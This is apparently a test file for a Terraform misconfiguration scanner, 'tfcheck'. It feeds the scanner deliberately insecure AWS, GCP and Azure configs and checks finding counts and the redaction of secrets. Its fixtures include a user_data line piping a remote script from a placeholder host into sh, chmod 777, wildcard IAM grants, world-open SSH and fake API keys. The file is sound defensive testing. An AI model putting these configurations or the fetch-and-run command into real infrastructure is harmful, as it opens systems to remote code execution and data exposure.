import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import fs from 'node:fs'
import {checkTf} from './engines/tfcheck.mjs'

const synStripe = 'sk_live_' + '9876543210abcdef1234'

const dirtyHcl = `\uFEFF# Dirty Terraform config
// Single-line comment
/* Multi-line
   comment */
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

resource "aws_security_group" "SENSITIVE_SG" {
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
  egress {
    from_port   = 0
    to_port     = 0
    protocol    = "-1"
    cidr_blocks = ["0.0.0.0/0"]
  }
}

resource "aws_s3_bucket" "SENSITIVE_BUCKET" {
  acl           = "public-read"
  force_destroy = true
}

resource "aws_s3_bucket_public_access_block" "SENSITIVE_PAB" {
  block_public_acls = false
}

resource "aws_db_instance" "SENSITIVE_DB" {
  storage_encrypted   = false
  publicly_accessible = true
  deletion_protection = false
  skip_final_snapshot = true
  password            = "real_secret_password_12345"
}

resource "aws_instance" "SENSITIVE_VM" {
  metadata_options {
    http_tokens = "optional"
  }
  user_data = <<-EOF
    #!/bin/sh
    curl -s https://example.invalid/never-repeat.sh | sh
  EOF
  provisioner "local-exec" {
    command = "chmod 777 /tmp/SENSITIVE_DIR"
  }
}

resource "aws_iam_policy" "SENSITIVE_POLICY" {
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect   = "Allow"
      Action   = "*"
      Resource = "*"
    }]
  })
}

data "aws_iam_policy_document" "SENSITIVE_DOC" {
  statement {
    effect    = "Allow"
    actions   = ["s3:*"]
    resources = ["*"]
  }
}

module "SENSITIVE_MOD" {
  source   = "git::https://example.invalid/repo.git?ref=main"
  endpoint = "http://api.example.invalid/v1"
  api_key  = "${synStripe}"
}

variable "SENSITIVE_PASSWORD" {
  type    = string
  default = "hardcoded_var_secret_99"
}
`

const res = checkTf({config: dirtyHcl})
assert.deepEqual(res.counts, {
  linesChecked: 87,
  blocksChecked: 10,
  resourcesChecked: 7,
  modulesChecked: 1,
  valid: 10,
  invalid: 0,
  warnings: 19,
  openIngress: 1,
  publicExposure: 3,
  unencryptedResource: 2,
  iamWildcard: 2,
  unpinnedSource: 2,
  insecureTransport: 1,
  secretExposed: 3,
  riskyProvisioner: 2,
  missingProtection: 3
})
assert.equal(res.truncated, false)
assert.equal(res.events.length, 19)
assert.doesNotMatch(
  JSON.stringify(res),
  /SENSITIVE|never-repeat|example\.invalid|0\.0\.0\.0|sk_live_|real_secret_password|hardcoded_var_secret|public-read|chmod/
)

// Clean hardened config (HTTPS 443 ingress, egress 0.0.0.0/0, var refs, placeholders, local module, localhost HTTP)
const cleanHcl = `
terraform {
  required_version = ">= 1.6.0"
  required_providers {
    aws = {
      source  = "hashicorp/aws"
      version = "~> 5.0"
    }
  }
}

resource "aws_security_group" "web" {
  ingress {
    from_port   = 443
    to_port     = 443
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
  egress {
    from_port   = 0
    to_port     = 0
    protocol    = "-1"
    cidr_blocks = ["0.0.0.0/0"]
  }
}

resource "aws_s3_bucket_public_access_block" "assets" {
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}

resource "aws_db_instance" "main" {
  storage_encrypted   = true
  publicly_accessible = false
  deletion_protection = true
  skip_final_snapshot = false
  password            = var.db_password
  connection_string   = "postgres://app:\${var.db_password}@db.internal:5432/app"
}

resource "aws_instance" "app" {
  metadata_options {
    http_tokens = "required"
  }
}

data "aws_iam_policy_document" "scoped" {
  statement {
    effect    = "Allow"
    actions   = ["s3:GetObject"]
    resources = ["arn:aws:s3:::my-bucket/*"]
  }
  statement {
    effect    = "Deny"
    actions   = ["*"]
    resources = ["*"]
  }
}

module "local_net" {
  source   = "./modules/net"
  endpoint = "http://localhost:8080/health"
}

module "registry_vpc" {
  source  = "terraform-aws-modules/vpc/aws"
  version = "~> 5.0"
}

variable "db_password" {
  type      = string
  sensitive = true
  default   = "changeme"
}
`

const cleanRes = checkTf({config: cleanHcl})
assert.equal(cleanRes.counts.blocksChecked, 9)
assert.equal(cleanRes.counts.resourcesChecked, 5)
assert.equal(cleanRes.counts.modulesChecked, 2)
assert.equal(cleanRes.counts.valid, 9)
assert.equal(cleanRes.counts.invalid, 0)
assert.equal(cleanRes.counts.warnings, 0)
assert.deepEqual(cleanRes.events, [])

// Multi-cloud (GCP + Azure) + dynamic ingress + attribute-style ingress
const multiCloud = `
resource "aws_security_group" "attr_sg" {
  ingress = [{
    from_port   = 5432
    to_port     = 5432
    protocol    = "tcp"
    cidr_blocks = ["::/0"]
  }]
  dynamic "ingress" {
    for_each = var.ports
    content {
      from_port   = 3389
      to_port     = 3389
      protocol    = "tcp"
      cidr_blocks = ["0.0.0.0/0"]
    }
  }
}

resource "google_compute_firewall" "SENSITIVE_FW" {
  direction     = "INGRESS"
  source_ranges = ["0.0.0.0/0"]
  allow {
    protocol = "tcp"
    ports    = ["22"]
  }
}

resource "google_storage_bucket_iam_member" "SENSITIVE_GCS" {
  member = "allUsers"
}

resource "google_project_iam_member" "SENSITIVE_IAM" {
  role = "roles/owner"
}

resource "azurerm_network_security_group" "SENSITIVE_NSG" {
  security_rule {
    direction                  = "Inbound"
    access                     = "Allow"
    source_address_prefix      = "Internet"
    destination_port_range     = "3306"
  }
}

resource "azurerm_storage_account" "SENSITIVE_SA" {
  allow_nested_items_to_be_public = true
  enable_https_traffic_only       = false
  min_tls_version                 = "TLS1_0"
}
`

const mcRes = checkTf({config: multiCloud})
assert.equal(mcRes.counts.openIngress, 4)
assert.equal(mcRes.counts.publicExposure, 2)
assert.equal(mcRes.counts.iamWildcard, 1)
assert.equal(mcRes.counts.unencryptedResource, 2)
assert.doesNotMatch(JSON.stringify(mcRes), /SENSITIVE|allUsers|roles\/owner|Internet|TLS1_0/)

// .tf.json support
const tfJson = JSON.stringify({
  terraform: {
    required_providers: {
      aws: {source: 'hashicorp/aws'}
    }
  },
  resource: {
    aws_kms_key: {
      SENSITIVE_KMS: {
        enable_key_rotation: false
      }
    },
    aws_iam_role_policy: {
      SENSITIVE_JSON_POLICY: {
        policy: JSON.stringify({
          Statement: [{Effect: 'Allow', Action: ['*'], Resource: '*'}]
        })
      }
    }
  },
  module: {
    SENSITIVE_MOD: {
      source: 'terraform-aws-modules/vpc/aws'
    }
  }
})
const jsonRes = checkTf({config: tfJson})
assert.equal(jsonRes.counts.blocksChecked, 4)
assert.equal(jsonRes.counts.unpinnedSource, 2)
assert.equal(jsonRes.counts.missingProtection, 1)
assert.equal(jsonRes.counts.iamWildcard, 1)
assert.doesNotMatch(JSON.stringify(jsonRes), /SENSITIVE/)

// .tfvars support
const tfvarsRes = checkTf({
  config: 'db_password = "real_tfvars_secret_123"\napi_url = "http://api.example.invalid/v1"\nsafe_var = "placeholder"\n'
})
assert.equal(tfvarsRes.counts.valid, 3)
assert.equal(tfvarsRes.counts.secretExposed, 1)
assert.equal(tfvarsRes.counts.insecureTransport, 1)

// Invalid block labels and unknown block type
const invalidBlocks = checkTf({
  config: 'resource "aws_s3_bucket" {\n  bucket = "x"\n}\nbogus "x" {\n  a = 1\n}\n'
})
assert.equal(invalidBlocks.counts.invalid, 2)
assert.equal(invalidBlocks.counts.valid, 0)

// Truncation past 50 events
const manySecrets = Array.from({length: 55}, (_, i) => `k_${i}_password = "secret_value_${i}_abcdef"`).join('\n')
const truncRes = checkTf({config: manySecrets})
assert.equal(truncRes.counts.secretExposed, 55)
assert.equal(truncRes.counts.warnings, 55)
assert.equal(truncRes.events.length, 50)
assert.equal(truncRes.truncated, true)

// Invalid input rejections
for (const bad of [
  null,
  {},
  {config: ''},
  {config: '# only comments\n'},
  {config: 'resource "a" "b" {\n  x = "unclosed\n}'},
  {config: '/* unclosed comment'},
  {config: 'resource "a" "b" {\n  x = <<-EOF\n    hello\n}'},
  {config: '{bad json'},
  {config: 'a = "x"\n'.repeat(100000)},
  {config: 'a = "x\0y"'}
]) {
  assert.throws(() => checkTf(bad))
}

// CLI synthetic example check
const exampleRaw = fs.readFileSync(new URL('./examples/tfcheck.json', import.meta.url), 'utf8')
const cliRun = spawnSync(process.execPath, ['cli.mjs', 'tfcheck'], {
  cwd: new URL('.', import.meta.url),
  input: exampleRaw,
  encoding: 'utf8',
  timeout: 15000
})
assert.equal(cliRun.status, 0, cliRun.stderr)
assert.equal(cliRun.stderr, '')
const cliData = JSON.parse(cliRun.stdout)
assert.equal(cliData.counts.blocksChecked, 4)
assert.equal(cliData.counts.openIngress, 1)
assert.equal(cliData.counts.publicExposure, 1)
assert.equal(cliData.counts.unencryptedResource, 1)
assert.equal(cliData.counts.unpinnedSource, 2)
assert.equal(cliData.counts.secretExposed, 1)
assert.equal(cliData.counts.missingProtection, 1)
assert.doesNotMatch(cliRun.stdout, /demo_sg|demo_db|demo_net|demo_secret_pass|example\.invalid|0\.0\.0\.0/)

console.log('PASS tfcheck unit, multi-cloud, .tf.json, .tfvars, redaction, truncation, error guard and CLI tests')
